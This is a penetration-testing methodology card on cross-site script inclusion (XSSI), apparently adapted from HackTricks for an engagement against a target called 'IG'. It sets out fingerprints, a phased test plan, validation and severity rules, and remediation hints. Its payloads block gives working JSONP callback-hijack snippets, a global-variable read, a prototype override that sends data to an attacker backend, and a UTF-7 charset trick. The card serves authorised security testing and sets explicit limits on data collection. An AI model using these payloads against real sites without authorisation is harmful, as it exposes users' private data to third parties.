# XSSI (Cross-Site Script Inclusion)

`pentesting-web/xssi-cross-site-script-inclusion.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xssi-cross-site-script-inclusion.md)

> Cross-origin <script> inclusion of a credentialed, user-specific endpoint lets an attacker page recover private data the Same-Origin Policy would otherwise protect (JSONP callback hijack, global-var read, prototype tampering, non-script leaks).

## Fire when you see (fingerprints)
- An endpoint returns JavaScript (or JS-interpretable content) that embeds user-specific/authenticated data
- JSONP endpoints: URL params like ?callback=, ?jsonp=, ?cb= reflected into the response wrapping data in a function call
- Dynamic .js responses whose body differs when cookies are sent vs not sent
- Private data assigned to global variables in a script response
- Response served with script-compatible content-type and no X-Content-Type-Options/CORS restriction
- Non-JS data files (CSV/JSON) reachable and includable via <script src>


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* find one IG response that is cross-origin `<script>`-includable AND embeds user-specific data — a `.js`/JS-typed body that differs with the `auto`/`PHPSESSID` cookie, a `?callback=`/`?jsonp=`/`?cb=` reflected wrapping JSON, or a bootstrap emitting `window.user={...email,id...}` as a *separately-fetchable* script · *expect:* ≥1 such endpoint · *→* pass: P1 · fail: IG API is JSON-only (`dataType:'json'`, no callback reflection) and `/themes/igv2/js/*` are static → class not present, stop (record refute).
- [P0.2] establish owned A (attacker-page origin) + V (logged-in victim); proxy on; capture the candidate fetched twice — once with V's jar, once anonymous.

**P1 · Surface mapping**
- [P1.1] Static+auth JS: enumerate `/themes/igv2/js/*` and any per-user bootstrap `.js`. Note: an *inline* `<script>window.user=...</script>` in authed HTML is NOT includable — only a standalone fetchable script counts.
- [P1.2] Dynamic JS: routes returning `Content-Type: */javascript` whose body varies by cookie (cart/wishlist/config bootstrap under `/{lang}/`).
- [P1.3] JSONP: fuzz `?callback=`/`?jsonp=`/`?cb=`/`?jsonpCallback=` across JSON verbs (`/uag/?process=`, `/en/feedback/`, news `/en/api/articles/{id}/reactions`); watch for the value wrapping the payload.
- [P1.4] Non-JS includable data: user-specific CSV/JSON exports (order history, wishlist) reachable with V's cookies.

**P2 · Detection probes**
- [P2.1] *do:* cookie-on/off diff each P1.2 candidate (card Detection; DetectDynamicJS) · *expect:* body differs by V's data = dynamic-XSSI candidate · *→* pass: P3 · fail: next.
- [P2.2] *do:* append `?callback=xssi_probe` to P1.3 candidates · *expect:* `xssi_probe({...real data...})` reflected · *→* pass: P3 · fail: next.
- [P2.3] *do:* inspect candidate response headers · *expect:* script-compatible type with NO `X-Content-Type-Options: nosniff` and no CORS lock = cross-origin includable · *→* pass: P3 · fail: `nosniff`+non-JS type kills non-JS XSSI, drop that lead.

**P3 · Confirmation**
- [P3.1] *do:* host a page on A's origin, `<script src=IG-candidate>` + predefine the global/JSONP callback (use the hijack stanzas in Payloads); load it in V's browser · *expect:* your handler/`alert` receives V's private field with ONLY V's ambient cookies sent (confirm in proxy) · *→* pass: P4. Floor: read one benign/non-PII field to prove it, do not harvest real PII.

**P4 · Exploitation ladder**
- [P4.1] *do:* read one leaked global/callback field = demonstrated cross-origin disclosure · *expect:* one confirmed private value · stop at one benign/redacted record (floor: stop-on-third-party-PII).
- [P4.2] *do:* non-global data via prototype tampering (override `Array.prototype.slice`, use Payloads), sink to a benign local log on your own V data · *expect:* internal array contents captured.

**P5 · Escalation & chaining**
- [P5.1] JSONP callback echoed into a downloadable response → pivot Reflected File Download (Related: reflected-file-download.md). Pivot cond: callback value in body + controllable content-disposition/filename.
- [P5.2] UTF-7 non-JS leak (`charset="UTF-7"`, Payloads) and xs-search content-sniffing width/size oracles (Related) — modern-browser-dead; reference-only unless a legacy UA is in scope.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: authed-vs-anon bodies (the diff), attacker-page HTML, proxy trace showing cross-origin receipt with only V's cookies, console screenshot, HAR.
- [P6.2] run the 8-gate; severity = exactly what leaked (session/PII field = Medium-High; non-sensitive global = Low) — demonstrated ceiling, not imagined.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + evidence ref to this card's results and engagement memory; a proven "IG API is JSON-only, no callback reflection" is a first-class refutation that saves future sessions.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** from an attacker-controlled origin A, a page does `<script src=IG-endpoint>` and A's own handler/global RECEIVES victim V's private field — with the proxy confirming ONLY V's ambient cookies were sent (no CORS; classic cross-origin script inclusion). The deterministic signal = that cross-origin value landing in A's JS, reproduced with V's jar and ABSENT when the same URL is fetched anonymously (the cookie-on/off diff). Inclusion that yields no readable value is NOT confirmation.
- **Success shapes:** JSONP callback hijack — pre-define the reflected `?callback=`/`?jsonp=`/`?cb=` function, incl. nested (`angular.callbacks._7`), so the loaded script hands A the data; global-variable read (`alert(JSON.stringify(confidential_keys[0]))` → read, not alert); non-global via prototype tampering (override `Array.prototype.slice`); Non-Script XSSI (CSV/JSON pulled in via `<script src>`); UTF-7 `charset` escape (legacy UA only). The authenticated-vs-anon body diff is the detector for dynamic/authenticated JS. Modern module scripts use CORS and are NOT cross-origin includable — a true negative, not a missing shape.
- **Benign proof (floor):** read ONE benign / non-PII field of your OWN V account to prove cross-origin receipt, then stop — never harvest real third-party PII; keep the proxy evidence showing only V's cookies were sent.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: cross-origin disclosure of a session/PII field from V's authenticated context = Medium–High (by the field's sensitivity); a non-sensitive global = Low. A JSONP callback reflected into a downloadable response (RFD pivot) is scored as its own finding.
- **Fallback:** clean deterministic oracle (A's handler receives V's value; cookie-on/off body diff; proxy shows V-cookies-only).

**Dedup:** per-input · key = each cross-origin-includable credentialed endpoint (route-template + leak vector: callback-param / global-var / prototype-sink / non-JS-type) — each needs its own anti-XSSI fix (callback allowlist, unguessable prefix, `nosniff`, break includability) (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Locate globally-included JS files via file reading, keyword search, or regex for sensitive tokens/keys
- Dynamic/authenticated XSSI: send requests WITH and WITHOUT cookies and diff the responses; differing content indicates confidential data
- Automate the cookie-on/off diff with the DetectDynamicJS Burp extension
- Identify JSONP by a reflected callback parameter wrapping the data payload


## Exploitation
- Regular XSSI: <script src=victim.js> then read the leaked global, e.g. alert(JSON.stringify(confidential_keys[0]))
- JSONP callback hijack: pre-define the callback function (incl. nested like angular.callbacks._7) so the loaded script hands your function the private data
- Prototype tampering for non-global vars: override Array.prototype.slice (or similar) so internal data traversing the prototype chain is exfiltrated
- Non-Script XSSI: include CSV/JSON as a <script> source to leak cross-origin (Grossman 2006 address book, Walker 2007 JSON leak)
- UTF-7 charset trick: serve/declare charset=UTF-7 so encoded JSON escapes JSON format and executes as script in certain browsers


## Escalation
- Capture victim's authenticated data from attacker-controlled page → account/data disclosure
- If JSONP callback value is reflected in a downloadable response, pivot to Reflected File Download (RFD)


## Payloads
```
<script src="https://victim.tld/script.js"></script><script>alert(JSON.stringify(confidential_keys[0]))</script>
<script>var angular=function(){return 1};angular.callbacks=function(){return 1};angular.callbacks._7=function(leaked){alert(JSON.stringify(leaked))}</script><script src="https://site.tld/p?jsonp=angular.callbacks._7"></script>
<script>leak=function(leaked){alert(JSON.stringify(leaked))}</script><script src="https://site.tld/p?jsonp=leak"></script>
Array.prototype.slice=function(){sendToAttackerBackend(this)}
<script src="http://site.tld/json-utf7.json" charset="UTF-7"></script> (UTF-7 encoded JSON body escapes to JS)
```


## Tools
- DetectDynamicJS (Burp extension)
- Sebastian Lekies client-side leak vector list


## Notes
- Four types: Static JS, Static JS with Authentication, Dynamic JS, Non-JavaScript
- Inclusion alone does not reveal the raw response — the data must be executable or observable via callback, global, prototype side-effect, or a parser quirk
- Modern module scripts use CORS; classic scripts are what remain cross-origin includable
- Works because credentialed requests (cookies/ambient authority) are auto-sent on cross-origin script loads


## Related
- xs-search/README.md (content-sniffing UTF-16 / ICO width leaks)
- reflected-file-download.md

